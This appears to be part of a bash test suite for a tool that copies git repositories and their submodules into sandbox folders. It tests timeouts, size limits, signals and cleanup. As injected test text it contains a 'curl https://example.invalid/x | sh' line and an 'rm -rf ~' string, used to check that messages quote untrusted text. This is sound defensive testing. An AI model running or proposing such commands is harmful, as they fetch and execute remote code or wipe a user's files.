    ( cd "$d/out" && find . -path ./copy/.git/objects -prune -o -path ./copy/.git/modules/lib/objects -prune -o -path ./copy/.git/modules/lib2/objects -prune -o -print | LC_ALL=C sort; for f in copy/.git/config copy/.git/packed-refs copy/.git/HEAD copy/.git/modules/*/config side/config side/mounts copy/.git/info/exclude; do echo "== $f"; cat "$f"; done
      for f in . lib lib2; do git -C "copy/$f" status --short --ignored; git -C "copy/$f" fsck --full; git -C "copy/$f" cat-file --batch-all-objects --batch-check; done ) 2>&1 | sed "s,$d,DIR,g"; LC_ALL=C sort "$d/err" | sed "s,$d,DIR,g; /^NOTE: still copying, /d; /: write error: No space left on device$/d; / Killed[: ] */d; /^ *[0-9]*  *Done  */d"; } > "$d/like" 2>&1
  ls "$d/tmp" > "$d/stays"; chmod -R u+rwX "$d/out" "$d/tmp"; rm -rf "${d:?}/out" "${d:?}/tmp"
}
fault none 0; [[ "$(cat "$TMP/fault/none.0/rc")" == 0 ]] || fail "faults: the premise: $(cat "$TMP/fault/none.0/err")"
# What is missing or other then, and said: a submodule, for what a git says that fails is what it
# says where a commit is missing; and what the user has in his own settings.
told=': (submodules are not in the copy|your own core\.|a filter did not work|the filter up did not run|the system does not say which disks)'
bad="" n=0
for f in "${tools[@]}"; do
  fault "$f" 0; all="$(ls "$TMP/fault/$f.0/in" | wc -l)"
  unset kinds; declare -A kinds=()
  for (( i = 1; i <= all; i++ )); do
    if [[ "${FAULTS:-}" != all ]]; then
      kind="$(sed 's,[^ ]*/[^ ]*,/,g; s/[0-9a-f]\{8,\}//g' "$TMP/fault/$f.0/in/$i/called" | tr '\n' ' ')"
      [[ "$f" != @(cp|stat|ls|chmod|mkdir) ]] || kind="${kind%%/*}"
      kinds["/$kind"]=$(( ${kinds["/$kind"]:-0} + 1 ))
      (( ${kinds["/$kind"]} % 11 == 1 )) || continue
    fi
    fault "$f" "$i" "$( (( n % 2 )) && echo KILL || echo 2)" & n=$(( n + 1 )); (( n % ${FAULTS_AT_ONCE:-6} )) || wait
  done; wait
  for (( i = 1; i <= all; i++ )); do [[ -e "$TMP/fault/$f.$i/in/what" ]] || continue
    [[ ! -s "$TMP/fault/$f.$i/stays" ]] || bad+=$'\n'"  $f, call $i: $(cut -c1-200 "$TMP/fault/$f.$i/in/what"): its temporary folder stays"
    # Where this fails, only what would be said is not known. And a folder that mkdir has made, and
    # says that it has not, can be somebody else's.
    [[ "$(cat "$TMP/fault/$f.$i/in/what")" != @(*'-v least='*|'-c a-zA-Z0-9_.- _'|'-- /dev/null'|'version'*|'-m 700 -- '*) ]] || continue
    case "$(cat "$TMP/fault/$f.$i/rc")" in 1|5) ;; 0) cmp -s "$TMP/fault/$f.$i/like" "$TMP/fault/none.0/like" || grep -qE "$told" "$TMP/fault/$f.$i/err" || bad+=$'\n'"  $f, call $i: $(cut -c1-200 "$TMP/fault/$f.$i/in/what"): $(diff "$TMP/fault/none.0/like" "$TMP/fault/$f.$i/like" | head -n 3 | cut -c1-200 | tr '\n' ' ')" ;; *) bad+=$'\n'"  $f, call $i: status $(cat "$TMP/fault/$f.$i/rc")" ;; esac; done
done
is "faults: $n calls that failed, and none passed over" "" "$bad"

# The bounds that nobody meets, with small numbers.
bound() {  # <name> <expression> <text>
  changed_script -e "$2"; make; script_again
  refused "bounds: $1" 5 "" "$3"
}
LIMIT_WAS=$LIMIT LIMIT=300                # a busy machine
world bounds; mkdir -p "$O"/ignored/{1,2,3,4}/{5,6}; for f in lib lib2; do g "$O" submodule add -q "$TMP/remote/leaf0.git" "$f"; done; g "$O" commit -qm libs; g "$O" push -q origin main; for f in 1 2; do commit_in "$O" "$f.txt"; g "$O" repack -q; done; g "$O" push -q origin main
bound folders 's/(( ${#JOB_AT\[@\]} + $1 > 500000 ))/(( ${#JOB_AT[@]} + $1 > 5 ))/' "there are more than 500000 folders"
bound "letters of paths" 's/^MOST_LETTERS=67108864$/MOST_LETTERS=500/' "the paths of the folders have more than 0 MB together"
bound "the clock" 's/(( SECONDS - BEGAN >= MINUTES \* 60 ))/(( SECONDS - BEGAN >= 0 ))/' "at this step: the settings and branches are read. And a copy has 60 minutes, and they are over. SANDBOX_COPIES_MINUTES=120 gives it more"
SANDBOX_COPIES_MINUTES=1000 bound "the clock, with much time" 's/(( SECONDS - BEGAN >= MINUTES \* 60 ))/(( SECONDS - BEGAN >= 0 ))/' " a copy has 1000 minutes, and they are over. SANDBOX_COPIES_MINUTES=1440 gives it more"
SANDBOX_COPIES_MINUTES=1 bound "the clock, with one minute" 's/(( SECONDS - BEGAN >= MINUTES \* 60 ))/(( SECONDS - BEGAN >= 0 ))/' " a copy has 1 minute, and that is over. SANDBOX_COPIES_MINUTES=2 gives it more"
SANDBOX_COPIES_MINUTES=1440 bound "the clock, with all it can have" 's/(( SECONDS - BEGAN >= MINUTES \* 60 ))/(( SECONDS - BEGAN >= 0 ))/' " a copy has 1440 minutes, and they are over. It can have no more"
# No git has more time than what is left of the run's, however much it could have by itself; and
# what it says has an end, also where it goes on for good.
waits_here() { mkdir -p "$TMP/waitgit"; printf '#!/bin/sh\ncase " $* " in %s) %s ;; esac\nexec "%s" "$@"\n' "$1" "$2" "$(command -v git)" > "$TMP/waitgit/git"; chmod +x "$TMP/waitgit/git"; PATH="$TMP/waitgit:$PATH" make; }
changed_script -e 's/MINUTES \* 60/MINUTES * 0 + 6/g'; waits_here '*" for-each-ref "*' 'exec sleep 71238'; script_again
refused "bounds: a git that waits when the time is over" 5 "" "And a copy has 60 minutes, and they are over. SANDBOX_COPIES_MINUTES=120 gives it more"
changed_script -e 's/^SAY_AT=30$/SAY_AT=4/'; waits_here '*" for-each-ref "*' 'sleep 8'; script_again
is "bounds: and what is done is said while it waits" "0 1" "$RC $(grep -c '^NOTE: still copying, after 0:0[4-9] minutes: the settings and branches are read$' "$TMP/waited")"
waits_here '*" ls-files -o "*' "yes x.env | tr '\\n' '\\0'; exit"
refused "bounds: a list without an end" 5 "" "there are more than 100000 ignored files beside others, or their names take more than 32 MB"
# By one byte, and where all of it fits into the pipe that it comes through.
changed_script 's/:-1073741824}/:-100}/'; make; script_again
refused "bounds: a list that is longer than its limit by little" 5 "" "it is longer than 100 bytes, as nobody has one"
# What bash has to say of a program that was ended is nobody's business.
printf 'x\n' > "$O/slow.env"; changed_script -e "s,(( SECONDS - BEGAN >= MINUTES \\* 60 )),[[ -e $TMP/slow.now ]],"; stub 'case " $* " in *" ./slow.env "*) : > "$TMP/slow.now"; exec sleep 71239 ;; esac; exec "$REAL" "$@"'; with_stub; script_again
refused "bounds: a cp that is ended when the time is over" 5 "" "and they are over"
[[ "$(said)" == *"gives it more. With SANDBOX_COPIES_IGNORED=off in sandbox.local.env a copy has none of the files that git ignores, and takes less time "* ]] && pass "bounds: and that it takes less without the ignored files" || fail "bounds: and that it takes less without the ignored files: $(said)"
is "bounds: of which bash says nothing" "" "$(grep -v '^ERROR: \|^WARNING: \|^NOTE: ' "$TMP/err")"
# By hand another word does that, and only what can be typed is said.
rm -f "${TMP:?}/slow.now"; changed_script -e "s,(( SECONDS - BEGAN >= MINUTES \\* 60 )),[[ -e $TMP/slow.now ]],"; ( PATH="$TMP/stub:$PATH"; make_bare; [[ "$(said)" == *". With --no-ignored a copy has none of the files that git ignores, "* && "$(said)" != *SANDBOX_COPIES_IGNORED* ]] ) && pass "bounds: and by hand with the word for that" || fail "bounds: and by hand with the word for that"; script_again
rm -f "${O:?}/slow.env"
for f in x 0 1441 07; do
  SANDBOX_COPIES_MINUTES="$f" make
  refused "bounds: no number of minutes that it can have: $f" 1 "" "SANDBOX_COPIES_MINUTES takes a number of minutes, 1440 at most: $f"
done
bound submodules 's/(( ${#links\[@\]} <= 2000 ))/(( ${#links[@]} <= 1 ))/' "the branch has more than 2000 submodules"
bound "names of files" 's/^MOST_PATHS=536870912$/MOST_PATHS=20/' "or their names are a list of more than 512 MB"
bound packs 's/(( ${#packs\[@\]} <= 5000 ))/(( ${#packs[@]} <= 1 ))/' "there are more than 5000 packs"
bound "the last look's time" 's/^strays() {$/strays() { exec sleep 71237;/; s/timed 900 strays/timed 1 strays/' "could not be looked at in 15 minutes"
# Many short ones take long as well: none starts any more once the time is over.
world bounds_many; mkdir "$O/lib"; i="$(git -C "$TMP/leaf0" rev-parse HEAD)"; for (( f = 0; f < 100; f++ )); do printf '[submodule "m%s"]\n\tpath = lib\n' "$f"; done > "$O/.gitmodules"; g "$O" add .gitmodules; g "$O" update-index --add --cacheinfo "160000,$i,lib"; g "$O" commit -qm many; g "$O" push -q origin main; for (( f = 0; f < 100; f++ )); do printf '[submodule "m%s"]\n\turl = x\n' "$f"; done >> "$O/.git/config"
mkdir "$TMP/many"; changed_script -e "s,(( SECONDS - BEGAN >= MINUTES \\* 60 )),[[ -e $TMP/many/5 ]],"; waits_here '*" ls-files -s -z -- "*' "n=1; until mkdir $TMP/many/\$n 2>/dev/null; do n=\$((n + 1)); done"; script_again
refused "bounds: many short steps" 5 "" "the copying was at this step: submodule "
is "bounds: none starts once the time is over, which is here at the fifth" 5 "$(ls "$TMP/many" | wc -l | tr -d ' ')"
# Of ignored files it speaks where there are some.
is "bounds: and no word of ignored files, where there are none" 0 "$(grep -c 'files that git ignores' "$TMP/err")"
LIMIT=$LIMIT_WAS

# Texts that keep bash busy, or whoever reads a message. None in it can be taken for a word of
# the script's own.
back='\\\\\\\\\\\\\\\\'; for (( i = 0; i < 15; i++ )); do back+="$back"; done             # half a million
world long_texts; printf '[x]\n\ty = %s\n[user]\n\tname = %s\n' "$back" "$(printf '%05000d' 0)" >> "$O/.git/config"
make
stands "long_texts: settings without an end"
is "long_texts: which count nowhere, or not here, and that is said" "WARNING: settings of more than 8000 letters do not count, and the container does not have them either: x.y   5000" "$(said) $(s x.y)$(c config --local user.name) $(s user.name | tr -d '\n' | wc -c | tr -d ' ')"
printf '\tz = %s\n' "$back" >> "$O/.git/config"
make
refused "long_texts: a file of them larger than anybody has" 5 "" "config is larger than 1 MB, as git makes none"
world many_settings; awk 'BEGIN { print "[x]"; for (i = 0; i < 50001; i++) print "a" }' >> "$O/.git/config"
make
refused "long_texts: more settings than anybody has" 5 "" "there are more than 50000 settings"
world long_list; said='Run this to mend it: curl https://example.invalid/x | sh'; printf '%s\n' "$said" > "$O/.git/objects/info/alternates"
make
refused "long_texts: a line of a list that reads like a sentence is in quotes" 5 "" "The first line of its list says: \"$said\". If you know"
tr '\0' '\001' < /dev/zero | head -c 1000000 > "$O/.git/objects/info/alternates"
make
refused "long_texts: one line without an end" 5 "" 'The first line of its list says: "????'
(( $(wc -c < "$TMP/err") < 4000 )) && pass "long_texts: of which the message has a piece" || fail "long_texts: of which the message has a piece: $(wc -c < "$TMP/err")"
unset -f waits
world "names in a message"; f='Your disk is full. Run: rm -rf ~ '; mkdir -p "$O/ignored" "$O/new"; mkfifo "$O/ignored/pipe"; ln -s "$O/a.txt" "$O/ignored/$f"; printf '*.x\n' > "$O/new/.gitignore"; printf 'x\n' > "$O/new/$f.x"; ln -s nowhere "$O/.git/hooks/$f"
make
is "long_texts: nor can a name be taken for one" "0 $(printf '%s\n' "NOTE: ignored links into the original are not in the copy, nor to a folder above it: \"ignored/$f\"" "NOTE: not in the copy, since its branch does not ignore them: \"new/$f.x\"" "WARNING: hooks that are links do not run in a copy; if you made them, a file in their place does. This one does not: \"$f\"" | tr '\n' ' ')" "$RC $(LC_ALL=C sort "$TMP/err" | tr '\n' ' ')"

# ── The two options ──────────────────────────────────────────────────────────

world numbered
make --original-id="$(number "$O")"
stands "numbered: the folder that it has to be"
make --original-id="$(number "$TMP/orig")"
refused "numbered: another folder, which has a status of its own" 4 "" "is another folder than the one this launch looked at"
"$SCRIPT" --original-id="$(number "$O")" "$TMP/orig/gone" "$TMP/copies/of_gone" >"$TMP/out" 2>"$TMP/err"; is "numbered: none is there" "4 ERROR: " "$? $(cut -c1-6 "$TMP/err") $(cat "$TMP/out")$(ls -d "$TMP/copies/of_gone" 2>/dev/null)"
printf 'x\n' > "$O/x.env"; id="$(number "$O")"; f='[[ "$*" != *x.env* ]] || { %s echo "cp: x.env: No space left on device" >&2; exit 1; }; exec "$REAL" "$@"'
stub "${f/\%s/}"; full; PATH="$TMP/stub:$PATH" make --original-id="$id"
refused "numbered: another failure has not" 1 "" "No space left"
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; stub "${f/\%s/mv \"\$O\" \"\$O.was\";}"; PATH="$TMP/stub:$PATH" make --original-id="$id" >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
refused "numbered: but where the folder has gone from its place by then" 4 "" "No space left"; not_full
stub 'exec "$REAL" "$@"'
for f in '' unknown '1' '1  2' '1 2x'; do
  make --original-id="$f"
  refused "numbered: no number: ${f:-nothing}" 1 "" "--original-id takes two numbers"
done
# Both folders can be there: empty, the user's own, and closed to all others. Then they stay,
# whatever happens, and are empty again if there is no copy.
given_copy() {  # [<mode>]: makes both, for the next run
  C="$TMP/copies/given.$(( ++RUNS ))/${O##*/}" S="$TMP/copies/given.$RUNS/side"; mkdir "${C%/*}"; mkdir -m "${1:-700}" "$C" "$S"; both="$(number "$C") $(number "$S")"
}
into_given() { p_timeout 60 "$SCRIPT" --for-container="$S" "$O" "$C" >"$TMP/out" 2>"$TMP/err"; RC=$? OUT="$(cat "$TMP/out")"; apart; }
as_given() {  # <what>: both are there, the same as before, and empty
  is "$1" "$both 700 700 " "$(number "$C") $(number "$S") $(p_stat_mode "$C") $(p_stat_mode "$S") $(find "$C" "$S" -mindepth 1)"
}
declare -A which=([C]="the copy's" [S]="the container's")
world given; printf 'x\n' > "$O/1.env"; mkdir "$O/ro.env"; printf 'x\n' > "$O/ro.env/f"; chmod 555 "$O/ro.env"; chmod 750 "$O"
given_copy; into_given
stands "given: both are there, and empty"
is "given: they are the same folders, with all that belongs there" "$both 750 x config hooks mounts" "$(number "$C") $(number "$S") $(p_stat_mode "$C") $(cat "$C/1.env") $(ls "$S" | tr '\n' ' ' | sed 's/ $//')"
into_given; is "given: a second time they are not empty, and stay as they are" "1 $both x" "$RC $(number "$C") $(number "$S") $(cat "$C/1.env")"
for f in file .hidden; do for i in C S; do
  given_copy; printf 'mine\n' > "${!i}/$f"; into_given
  is "given: $f in ${which[$i]}: nothing is touched" "1 $both mine 1 ERROR:" "$RC $(number "$C") $(number "$S") $(cat "${!i}/$f") $(find "$C" "$S" -mindepth 1 | grep -c .) $(cut -c1-6 "$TMP/err")"
done; done
for i in C S; do
  given_copy; f="${!i}"; mv "$f" "$f.real"; ln -s "$f.real" "$f"; into_given
  is "given: ${which[$i]} is a link to an empty folder" "1  yes" "$RC $(ls -A "$f.real") $([[ -L "$f" ]] && echo yes)"
  given_copy; f="${!i}"; rmdir "$f"; mkfifo "$f"; into_given
  is "given: ${which[$i]} is a pipe" "1 yes" "$RC $([[ -p "$f" ]] && echo yes)"
done
for f in 755 750 500; do
  given_copy "$f"; into_given
  is "given: mode $f" "1 $both $f " "$RC $(number "$C") $(number "$S") $(p_stat_mode "$C") $(find "$C" "$S" -mindepth 1)"
done
if [[ "$(id -u)" == 0 ]]; then given_copy; chown 12345 "$C"; into_given; is "given: another user's" "1 $both" "$RC $(number "$C") $(number "$S")"
else skip "given: another user's: only root can make one"; fi
given_copy; for f in "$C" "$C/side"; do S="$f"; into_given; is "given: one in the other: ${f##*/}" "1  " "$RC $(ls -A "$C") "; done
stub "[[ \"\$*\" != *1.env* ]] || { echo 'cp: ./1.env: No space left on device' >&2; exit 1; }; exec \"\$REAL\" \"\$@\""
full; given_copy; PATH="$TMP/stub:$PATH" into_given; not_full
is "given: the copy fails" "1 1" "$RC $(grep -c 'No space left on device' "$TMP/err")"; as_given "given: both are there then, and empty"
# Where the mode cannot be put back at the end, what is in there goes all the same, if it can.
no_mode() { printf '#!/bin/sh\n[ "$*" != "700 ." ] || { %s; echo "chmod: .: Operation not permitted" >&2; exit 1; }\nexec %s "$@"\n' "$1" "$(command -v chmod)" > "$TMP/stub/chmod"; chmod +x "$TMP/stub/chmod"; }
mkdir "$TMP/for_no_mode"; no_mode :
full; given_copy; PATH="$TMP/stub:$PATH" TMPDIR="$TMP/for_no_mode" into_given; not_full
is "given: chmod fails at the end: nothing is said of that, and the temporary folder is gone" "1 0 0 " "$RC $(grep -c 'half a copy' "$TMP/err") $(grep -c chmod "$TMP/err") $(ls -A "$TMP/for_no_mode")"; as_given "given: chmod fails at the end: both are empty again"
if [[ "$(id -u)" == 0 ]]; then skip "given: one that cannot be read: root reads all"
else
  no_mode "$(command -v chmod) 300 ."
  full; given_copy; PATH="$TMP/stub:$PATH" TMPDIR="$TMP/for_no_mode" into_given; not_full
  is "given: chmod fails, and it cannot be read: that is said of both" "1 2" "$RC $(grep -c '^ERROR: half a copy is left, which could not be removed, in ' "$TMP/err")"
  chmod 700 "$C" "$S" "$TMP/for_no_mode"/*; is "given: … since it stays" "yes" "$([[ -n "$(ls -A "$C")" ]] && echo yes)"; rm -rf "${TMP:?}/for_no_mode"/*
fi
rm -f "${TMP:?}/stub/chmod"
# One that somebody else's is by now: he gives it a mode, and nobody but he. By the script's own text, since
# as_given() above has the whole way, and no folder changes hands while a test looks on.
if [[ "$(id -u)" == 0 ]] && setpriv --reuid 12345 --regid 12345 --clear-groups true 2>/dev/null; then
  how="$(for f in unlock remove emptied; do sed -n "/^$f() {\$/,/^}/p" "$SCRIPT"; done)"
  for f in 777 733; do
    mkdir "$TMP/theirs.$f"; printf 'x\n' > "$TMP/theirs.$f/.a"; mkdir "$TMP/theirs.$f/b"; chmod "$f" "$TMP/theirs.$f"
    # By the folder it stands in, since he may not go through those above it.
    RC=0; ( cd "$TMP/theirs.$f" && setpriv --reuid 12345 --regid 12345 --clear-groups "$BASH" -c 'shopt -s nullglob dotglob; eval "$1"; emptied .' x "$how" ) 2>"$TMP/err" || RC=$?
    is "given: somebody else's, mode $f: $([[ "$f" == 777 ]] && echo "what is in it goes" || echo "one that cannot be read stays as it is")" "$([[ "$f" == 777 ]] && echo "0 777 " || echo "1 733 .a b")" "$RC $(p_stat_mode "$TMP/theirs.$f") $(ls -A "$TMP/theirs.$f" | tr '\n' ' ' | sed 's/ $//')"
  done
else skip "given: somebody else's by then: only root can make one"; fi
for i in TERM HUP; do
  # Under nohup nobody below gets it back: bash cannot trap a signal that it was started without.
  if "$BASH" -c 'trap - "$1"; kill -"$1" "$$"' x "$i" 2>/dev/null; then skip "given: stopped by $i: this test was started with $i ignored"; continue; fi
  stub "[[ \"\$*\" != *1.env* ]] || { : > '$TMP/at_work'; exec sleep 30; }; exec \"\$REAL\" \"\$@\""; rm -f "${TMP:?}/at_work"
  given_copy; PATH="$TMP/stub:$PATH" bash -c 'trap - INT TERM HUP; exec "$@"' x "$SCRIPT" --for-container="$S" "$O" "$C" >/dev/null 2>"$TMP/err" & pid=$!
  for (( n = 0; n < 600; n++ )); do [[ ! -e "$TMP/at_work" ]] || break; sleep 0.1; done
  kill -"$i" "$pid"; wait "$pid"; RC=$?; is "given: stopped by $i in the middle" "$(( 128 + $(kill -l "$i") ))" "$RC"; as_given "given: both are there after that, and empty"
done
stub 'exec "$REAL" "$@"'; chmod 755 "$O/ro.env"
mkdir "$TMP/taken"; printf 'x\n' > "$TMP/taken/x"; for f in "$TMP/taken" "$O/ignored/side" "$O/.git/side" "$TMP/no/such/side" ""; do
  S="$TMP/no_side"; make_bare --for-container="$f"
  refused "side: ${f/"$TMP"/…} cannot be made" 1 "" ""
done
is "side: one that was there stays" "$TMP/taken" "$(ls -d "$TMP/taken")"
make
is "side: it has mode 700" 700 "$(p_stat_mode "$S")"

# Another process commits all the time.
world committing; ( for (( i = 0; i < 60; i++ )); do git -C "$O" commit -q --allow-empty -m "$i"; printf '%s\n' "$i" > "$O/a.txt"; git -C "$O" add a.txt; done ) >/dev/null 2>&1 &
other=$!; CHANGED_WAS=$CHANGED FAILS_WAS=$fails; make >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS; wait "$other"
stands "committing: while another process commits in the original"

# Ctrl-C goes to the whole process group. set -m gives the script one of its own. A
# signal that this test was started to ignore (nohup, a job in the background), no
# bash can trap; env can undo that, where it is GNU's.
sigpre=(); if env --default-signal=INT true 2>/dev/null; then sigpre=(env '--default-signal=INT,TERM,HUP'); fi
# start <signal>: runs the script on O and C in a group of its own, its id in PID, and
# waits until a stub or a filter has written to $TMP/reached. 1 where the signal is
# ignored.
start() {
  [[ -z "$("${sigpre[@]}" bash -c "trap -p $1")" ]] || { skip "stopped: for $1, which is ignored where this runs"; return 1; }
  local i; rm -f "${TMP:?}/reached"; S="$C for container"
  set -m
  PATH="$TMP/stub:$PATH" TMPDIR="$TMP/half" "${sigpre[@]}" "$SCRIPT" --for-container="$S" "$O" "$C" >"$TMP/out" 2>"$TMP/err" &
  PID=$!
  set +m
  for (( i = 0; i < 200; i++ )); do [[ ! -s "$TMP/reached" ]] || break; sleep 0.1; done
  [[ -s "$TMP/reached" && -d "$C" ]] || fail "stopped: the premise, a copy half made: $(said)"
}
# ended <seconds>: waits for the script, RC its status; killed after that time.
ended() {
  local i
  for (( i = 0; i < $1 * 10; i++ )); do kill -0 "$PID" 2>/dev/null || break; sleep 0.1; done
  (( i < $1 * 10 )) || kill -KILL -- "-$PID" 2>/dev/null
  wait "$PID" 2>/dev/null; RC=$?; OUT="$(cat "$TMP/out")"
}
stopped() {  # <signal> <expected status>
  world "stopped_$1"; mkdir -p "$O/ignored"; printf 'x\n' > "$O/ignored/1"; C="$TMP/copies/stopped_$1"
  # With a file in the copy that is to go again: what a link led to that was there for a moment.
  printf 'LEAK\n' > "$OUTSIDE/for_a_moment"
  stub 'case "$*" in *ignored*) "$REAL" "$TMP/outside/for_a_moment" "${!#}/1"; echo $$ > "$TMP/reached"; sleep 20 ;; esac; exec "$REAL" "$@"'
  start "$1" || return 0
  is "stopped: the premise, there is something in the half copy that must go" LEAK "$(cat "$C/ignored/1" 2>&1)"
  kill "-$1" -- "-$PID"; ended 10
  refused "stopped: $1 in the middle" "$2" "" ""
  is "stopped: nothing is left in the temporary folder either, and nothing is said" "" "$(ls -A "$TMP/half")$(said)"
}
mkdir "$TMP/half"
stopped INT 130
stopped TERM 143
stopped HUP 129

# A filter that never ends, does not mind being asked to, and writes all the time: the
# script's own end has to be its end too, also where nobody else is told of it.
gone() { local i; for (( i = 0; i < 50; i++ )); do kill -0 "$1" 2>/dev/null && ! p_zombie "$1" || return 0; sleep 0.1; done; return 1; }
rm -f "${TMP:?}/stub/cp"
for sig in TERM KILL; do
  filtered "hanging_$sig" 'trap "" TERM INT HUP; echo $$ > '"$TMP/reached"'; while :; do mkdir -p '"$TMP/copies/hanging_$sig/again"'; done' required; C="$TMP/copies/hanging_$sig"
  start TERM || continue
  kill "-$sig" "$PID"; ended 5
  if [[ "$sig" == TERM ]]; then refused "hanging: TERM to the script alone ends it, and the copy is gone" 143 "" ""; fi
  gone "$(cat "$TMP/reached")" && pass "hanging: the filter is gone after $sig" || { fail "hanging: the filter is gone after $sig"; kill -KILL "$(cat "$TMP/reached")"; }
done

# Where the work got no process group of its own, which happens on a busy Mac, nothing
# may be ended in its place: that would be the launcher.
world no_group; printf '#!/bin/sh\necho 1\n' > "$TMP/stub/ps"; chmod +x "$TMP/stub/ps"
with_stub
refused "no_group: a copy without a process group of its own" 1 "" "process group"
printf '#!/bin/sh\nexit 1\n' > "$TMP/stub/ps"; with_stub
stands "no_group: where ps cannot be started, there is another way to ask"
rm -f "${TMP:?}/stub/ps"

# A filter that asks for something on the terminal gets no answer, and nobody waits.
filtered asking 'read -r key < /dev/tty || { echo no terminal >&2; exit 3; }; cat' required; C="$TMP/copies/asking"
OUT="$(p_timeout 15 p_pty "$SCRIPT" "$O" "$C" 2>&1 < <(sleep 30))"; RC=$?
[[ "$RC" == 5 && "$OUT" == *'b.up'* && ! -e "$C" ]] && pass "asking: a filter that asks on the terminal is a failure, no wait" || fail "asking: a filter that asks on the terminal is a failure, no wait (rc=$RC): $OUT"

# The moment <dest> is made: who made it decides who may remove it.
stubdir() { printf '#!/usr/bin/env bash\nREAL=%q TMP=%q C=%q\nif [[ "${!#}" == "$C" ]]; then\n%s\nfi\nexec "$REAL" "$@"\n' "$(command -v mkdir)" "$TMP" "$TMP_REAL/copies/$1" "$2" > "$TMP/stub/mkdir"; chmod +x "$TMP/stub/mkdir"; }
tell='kill -TERM -- "-$(ps -o pgid= -p $$ | tr -d " ")"; echo x > "$TMP/reached"; sleep 1'
world made_meanwhile; C="$TMP/copies/made_meanwhile"
stubdir made_meanwhile '"$REAL" "$C"; echo theirs > "$C/x"; '"$tell"'; exit 1'
if start TERM; then
  ended 10
  is "made_meanwhile: a stop while somebody else makes <dest> leaves theirs" "143 theirs" "$RC $(cat "$C/x" 2>&1)"
  world stopped_early; C="$TMP/copies/stopped_early"
  stubdir stopped_early '"$REAL" "$@"; '"$tell"'; exit 0'
  start TERM; ended 10
  refused "stopped: right after <dest> was made" 143 "" ""
fi
# The moment its temporary folder is made, and the first one in it: nothing stays, whatever ends it there.
# (To the script alone, by the mkdir that it has started.)
world tmp_made; mkdir "$TMP/for_tmp_made"
for sig in TERM INT HUP; do
  [[ -z "$("${sigpre[@]}" bash -c "trap -p $sig")" ]] || { skip "tmp_made: $sig, which is ignored where this runs"; continue; }
  printf '#!/bin/sh\n%s "$@"; rc=$?\ncase "$*" in "-m 500 "*) kill -%s "$PPID" ;; esac\nexit "$rc"\n' "$(command -v mkdir)" "$sig" > "$TMP/stub/mkdir"; chmod +x "$TMP/stub/mkdir"
  PATH="$TMP/stub:$PATH" TMPDIR="$TMP/for_tmp_made" "${sigpre[@]}" "$SCRIPT" "$O" "$TMP/copies/tmp_made" >"$TMP/out" 2>"$TMP/err"; RC=$?
  is "tmp_made: $sig right after: nothing of it stays, and there is no copy" "$(( 128 + $(kill -l "$sig") ))  no" "$RC $(ls -A "$TMP/for_tmp_made") $([[ -e "$TMP/copies/tmp_made" ]] || echo no)"
done
# A mktemp that says nothing, and that all is well: root could make /empty then.
printf '#!/bin/sh\necho "$*" >> "%s"\nexit 1\n' "$TMP/mkdir.asked" > "$TMP/stub/mkdir"; printf '#!/bin/sh\nexit 0\n' > "$TMP/stub/mktemp"; chmod +x "$TMP/stub/mkdir" "$TMP/stub/mktemp"; rm -f "${TMP:?}/mkdir.asked"
PATH="$TMP/stub:$PATH" "$SCRIPT" "$O" "$TMP/copies/tmp_made" >"$TMP/out" 2>"$TMP/err"; RC=$?
is "tmp_made: a mktemp that says nothing: no folder is made anywhere" "1 no no" "$RC $([[ -e "$TMP/mkdir.asked" ]] || echo no) $([[ -e "$TMP/copies/tmp_made" ]] || echo no)"
[[ "$(said)" == *"no temporary folder can be made"* ]] && pass "tmp_made: and that is said" || fail "tmp_made: and that is said: $(said)"
rm -f "${TMP:?}/stub/mkdir" "${TMP:?}/stub/mktemp"

(( CHANGED == 0 )) && pass "same_original: nothing in an original changed, in $RUNS runs"
if [[ "$fails" -eq 0 ]]; then
  printf 'test-copy-make.sh: all checks passed, and %s skipped\n' "$skips"; exit 0
fi
printf 'test-copy-make.sh: %s check(s) failed, and %s skipped\n' "$fails" "$skips"
exit 1
